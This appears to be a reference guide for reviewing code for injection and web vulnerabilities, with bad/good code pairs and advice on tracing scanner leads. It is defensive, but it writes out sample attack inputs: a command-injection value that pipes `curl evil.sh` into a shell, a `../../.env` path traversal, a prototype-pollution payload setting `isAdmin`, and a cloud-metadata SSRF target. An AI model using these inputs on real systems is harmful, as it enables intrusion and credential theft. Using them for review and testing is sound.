# Injection and web vulnerabilities

For each lead the scan reports, read the function and trace where the value comes from. The
pattern alone proves nothing; user-controlled input reaching the sink does.

**Sources (attacker-controlled):** request body, query string, URL params, headers, cookies,
uploaded file names and contents, webhook payloads, values read back from the database that a
user once typed, LLM output, deep-link parameters.

## Command injection

```js
// BAD: ?file=x;curl evil.sh|sh runs on the server
exec(`convert ${req.query.file} out.png`);
// GOOD: no shell, arguments as an array, value validated
execFile('convert', [safeName, 'out.png']);
```
```python
subprocess.run(f"convert {name} out.png", shell=True)        # BAD
subprocess.run(["convert", name, "out.png"])                 # GOOD (no shell=True)
```
Also: `os.system`, `eval`, `new Function`, `vm.runInNewContext`, PHP `system/shell_exec/eval`,
backticks. `eval` on anything from a request, file or LLM is Critical.

## SQL injection

String-built SQL with a request value is Critical on a public route. Parameterized queries and
ORM query builders are safe; see `data-access.md` for Prisma and `python-backends.md` for Python.
Watch for the sneaky cases: `ORDER BY ${sort}`, table/column names from input, `LIKE '%${q}%'`,
and `IN (${ids.join(',')})`. Column names cannot be parameterized: require an allowlist.

## Cross-site scripting (XSS)

Frameworks escape by default, so look only at the escape hatches: `dangerouslySetInnerHTML`,
`innerHTML`, `v-html`, `{@html}`, `|safe`, `<%- %>`, `{{{ }}}`, `document.write`, and server
code that builds HTML strings (`res.send("<h1>" + name)`).

- Stored XSS (value saved, then shown to other users or an admin page) is High.
- Rendering Markdown or LLM output as HTML without a sanitizer (DOMPurify, `bleach`,
  `rehype-sanitize`) is the most common AI-app XSS.
- `href={userUrl}` / `window.location = userUrl` allow `javascript:` URLs: allowlist `https:`.

## Access control on individual records (IDOR)

The most common serious bug in AI-written apps, and no scanner finds it: the handler checks that
the user is logged in but not that the record belongs to them.

```js
// BAD: any logged-in user reads any order by changing the id
const order = await Order.findById(req.params.id);
// GOOD: ownership is part of the query
const order = await Order.findOne({ _id: req.params.id, userId: session.user.id });
```
For every route/Server Action/handler the scan lists under `auth-route`, check three things at
the top: who is calling (authentication), may they touch *this* record (authorization), is the
input the expected shape (validation). Admin pages need a server-side role check, not a hidden
menu item. Sequential or guessable IDs in URLs (`/invite/1023`) for private pages are a finding
when the page needs no login: use long random IDs.

## Server-side request forgery (SSRF)

A server that fetches a user-supplied URL (link preview, image import, webhook tester, "fetch
this page for the AI") can be pointed at `http://169.254.169.254/` (cloud credentials),
`http://localhost:27017`, or internal admin pages. Require `https:`, resolve the host and reject
private/loopback/link-local ranges, and do not follow redirects blindly.

## Path traversal and file upload

```js
res.sendFile(path.join(uploadDir, req.query.name));   // BAD: name=../../.env
```
Resolve the path and verify it still starts with the allowed directory, or look files up by ID.

Uploads: check the size limit, an extension **and** content-type allowlist, a server-generated
file name (never the client's), storage outside the web root or in object storage, and no
execution permission. SVG and HTML uploads served from the app's own domain are stored XSS.
Unrestricted upload to a folder the web server executes (PHP, JSP) is Critical.

## Unsafe deserialization

`pickle.loads`, `yaml.load` without `SafeLoader`, PHP `unserialize`, Java `ObjectInputStream`,
`node-serialize` on data from a request, cookie, cache or uploaded file run attacker code.

## Open redirect, CSRF, CORS

- `redirect(req.query.next)`: allow only relative paths or an allowlisted host (phishing aid).
- CSRF matters when login uses cookies. Check that state-changing routes are not `GET`, that
  cookies are `SameSite=Lax` or stricter, and that CSRF protection was not switched off.
- CORS `*` on a public read-only API is fine. Reflecting any `Origin` together with
  `Access-Control-Allow-Credentials: true` lets any website act as the logged-in user: High.

## Error handling and logs

Stack traces, SQL errors or framework debug pages returned to users leak internals. Logs must not
contain passwords, full tokens, card numbers or resident registration numbers.

## Weak cryptography

- Passwords: bcrypt, scrypt or argon2 only. MD5, SHA-1, plain SHA-256, or reversible encryption
  for passwords is High. Plain-text passwords in the database are Critical.
- Tokens, reset codes, invitation codes: `crypto.randomBytes` / `secrets.token_urlsafe`, never
  `Math.random()` / `random.random()`.
- A JWT secret that is short, a dictionary word, or committed in the repo lets anyone forge a
  login as any user including admins: Critical.
- JWT handling (`jwt-weak-options`, `jwt-decode`): `ignoreExpiration: true`, `verify_exp:
  False`, the `none` algorithm, no `algorithms` allow-list in `verify`, or tokens valid for
  months with no way to revoke them. Reading a token with `decode` instead of `verify` is no
  check at all.
- Encrypting data (`weak-crypto`). The scanner marks the shapes; confirm what is being
  protected:
  - ECB mode (`aes-256-ecb`, `AES/ECB/…`, `MODE_ECB`): identical blocks encrypt identically, so
    patterns in the data show through. Not acceptable for personal data. Use an authenticated
    mode (AES-GCM) or a vetted library (libsodium, Fernet).
  - `crypto.createCipher` (no IV, key derived with MD5; removed from modern Node), DES/3DES,
    RC4: obsolete.
  - A fixed IV or nonce in the code, or one reused for every record: with CTR/GCM this breaks
    the encryption outright. A new random IV per encryption, stored next to the ciphertext.
  - The key in the source or in the same database as the data: the encryption protects against
    nothing an attacker with that access cannot undo. Key in a secret manager or environment
    variable, never in git (`safety-measures-checklist.md` 제7조).
  - CBC without an integrity check (no HMAC): ciphertext can be altered undetected.
  - A fast hash "to protect" phone numbers or 주민등록번호 (`sha256(phone)`): the input space
    is small enough to reverse by trying every value. Not anonymisation.
  - Low bcrypt cost (below 10), a fixed salt, or a home-made scheme (XOR, Base64 "encryption").
  - `Math.random()` for a key, IV, salt, token or coupon code.
  Tier by what is protected: passwords and unique identifiers follow `personal-data.md`;
  otherwise 🔷, 🔶 when the weakness exposes stored personal data to anyone with a copy of the
  database or backup.

## More injection and parsing issues

- **Server-side template injection**: user input used as the template itself
  (`render_template_string(input)`, `ejs.render(input)`, `Handlebars.compile(input)`,
  `new Function` templates): code execution, Critical.
- **Prototype pollution** (`prototype-pollution` lead): deep-merging request JSON into objects
  (`_.merge(config, req.body)`) lets `{"__proto__": {"isAdmin": true}}` change every object.
- **XXE** (`xxe` lead): XML parsers resolving external entities read local files and make
  requests. Disable DTDs/external entities; SVG and DOCX/XLSX uploads are XML too.
- **Archive extraction** (`archive-extract` lead): entries named `../../app/server.js` overwrite
  files (zip slip). Check each resolved path stays inside the target folder; limit total size
  (zip bombs).
- **ReDoS** (`regex-from-input` lead): user input compiled as a regular expression, or
  catastrophic patterns such as `(a+)+$` applied to input; use escaping and timeouts.
- **Header and e-mail injection**: user input with `\r\n` in response headers, redirect
  locations or e-mail headers (`To`, `Subject`) adds headers or recipients.
- **CSV/Excel formula injection**: exported cells starting with `=`, `+`, `-`, `@` run as
  formulas when an admin opens the export. Prefix them with `'` in exports of user-entered text
  (Low; Medium for admin exports).
- **GraphQL** (`graphql-open` lead): introspection and playground enabled in production,
  no depth/complexity limits, resolvers missing the same ownership checks as REST routes.
- **WebSockets**: authenticate the connection (not only the page), check ownership for every
  room/channel subscription, validate `Origin`.
- **Host header** (`host-header` lead): links in e-mails (password reset, invitations) built from
  the request host can point to an attacker's domain. Use a configured base URL.
- **Error exposure** (`error-exposure` lead): returning `err`, `err.stack` or database errors to
  the client.

## Request values that travel through a variable (`tainted-*` leads)

Single-line patterns only see `find(req.body)`. Real code does this:

```js
const { filter = {}, sort } = req.body || {};      // filled from the request
const items = await orders.find(filter).sort(sort); // used two lines later
```

The scanner follows names that were destructured or assigned from the request inside one file
and reports where they reach a dangerous call:

| Lead | Sink | Reference |
|---|---|---|
| `tainted-query` | Database filter, sort or update object (`find`, `where`, `updateOne`…) | `mongodb-nosql.md`, SQL injection above |
| `tainted-mass-assignment` | The whole object written to the database (`$set: body`, `create(data)`, `**payload`) | `data-access.md`: the caller sets `role`, `price`, `ownerId` |
| `tainted-path` | File read/write/delete/send | Path traversal above, `files-uploads-and-storage.md` |
| `tainted-fetch` | Server-side HTTP request | SSRF above |
| `tainted-command` | Shell or process call | Command injection above |
| `tainted-sql` | Pasted into an SQL string | SQL injection above |
| `tainted-redirect`, `tainted-regex`, `tainted-html` | Redirect target, regular expression (ReDoS), HTML output (XSS) | The matching sections above |

Each is a lead: read from the source line to the sink and look for what breaks the chain
(schema validation with zod/joi/pydantic that fixes the shape, a cast to string or number, an
allow-list lookup). It does not follow values across files, through function calls, or in
languages other than JavaScript/TypeScript and Python: for those, trace by hand from each
entry point as before.

Related leads: `role-from-request` (role, price, owner or status taken from the body),
`unbounded-list` (the caller chooses how many rows to fetch), `env-in-response` (environment
or server internals sent to the caller: often the fastest way to leak every key at once, 🛑),
`otp-in-response` (the verification code returned in the HTTP response instead of only by
SMS/e-mail: the check verifies nothing, 🛑).
